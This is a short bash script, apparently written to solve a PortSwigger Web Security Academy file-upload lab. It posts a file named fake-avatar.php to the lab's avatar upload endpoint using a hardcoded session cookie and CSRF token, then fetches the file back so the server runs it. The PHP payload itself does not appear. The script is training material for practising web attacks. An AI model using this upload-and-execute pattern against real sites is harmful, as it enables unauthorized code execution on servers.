#! /usr/bin/env bash

set -euo pipefail

upload() {
  result=$(curl -sS -i -L -X POST \
  --cookie "session=kS49OZU4No29isgCKBackhwjsCJiF0Om" \
  -F "user=wiener" \
  -F "csrf=h8Ekmg2NIWMGUdi77zcRnH5Fw578yEOl" \
  -F "avatar=@fake-avatar.php" \
  "https://0ab8007e0345836380ed1cbd00610070.web-security-academy.net/my-account/avatar"
 )

  echo "done"
  echo "$result"
}

get() {
  curl -siSL \
  --cookie "session=kS49OZU4No29isgCKBackhwjsCJiF0Om" \
  "https://0ab8007e0345836380ed1cbd00610070.web-security-academy.net/files/avatars/fake-avatar.php"
}

# upload
get
